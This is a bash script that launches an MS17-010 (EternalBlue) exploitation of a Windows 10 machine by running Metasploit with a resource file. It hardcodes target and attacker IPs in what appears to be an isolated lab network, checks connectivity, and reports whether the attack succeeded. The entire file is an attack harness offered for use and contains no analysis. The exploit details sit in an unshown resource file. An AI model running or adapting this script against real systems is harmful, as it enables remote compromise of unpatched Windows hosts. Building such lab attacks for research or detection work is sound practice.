#!/bin/bash
# run_attack.sh - Execute MS17-010 (EternalBlue) attack via Metasploit
# Usage: ./run_attack.sh
# This script automates the exploitation of Windows 10 VM using MS17-010 vulnerability

set -e

echo "========================================"
echo "MS17-010 EternalBlue Attack Script"
echo "========================================"
echo "Starting attack at: $(date)"
echo ""

# Configuration
TARGET_IP="192.168.56.10"
ATTACKER_IP="192.168.56.20"
ATTACK_SCRIPT="msf/ms17_010.rc"

# Check if Metasploit resource script exists
if [ ! -f "$ATTACK_SCRIPT" ]; then
    echo "[ERROR] Attack script not found: $ATTACK_SCRIPT"
    exit 1
fi

# Check if we can reach target
echo "[*] Testing connectivity to target: $TARGET_IP"
if ! ping -c 1 -W 2 "$TARGET_IP" &> /dev/null; then
    echo "[!] WARNING: Cannot reach target $TARGET_IP"
    echo "[!] Make sure Windows 10 VM is running and network is configured"
    # Continue anyway - VM might be booting
fi

# Execute Metasploit attack
echo "[*] Launching Metasploit with resource script: $ATTACK_SCRIPT"
echo "[*] Target: $TARGET_IP | Attacker: $ATTACKER_IP"
echo ""

# Run msfconsole with resource script
msfconsole -q -r "$ATTACK_SCRIPT"

EXIT_CODE=$?

echo ""
echo "========================================"
echo "Attack completed at: $(date)"
echo "Exit code: $EXIT_CODE"
if [ $EXIT_CODE -eq 0 ]; then
    echo "Status: SUCCESS ✓"
else
    echo "Status: FAILED ✗"
fi
echo "========================================"

exit $EXIT_CODE
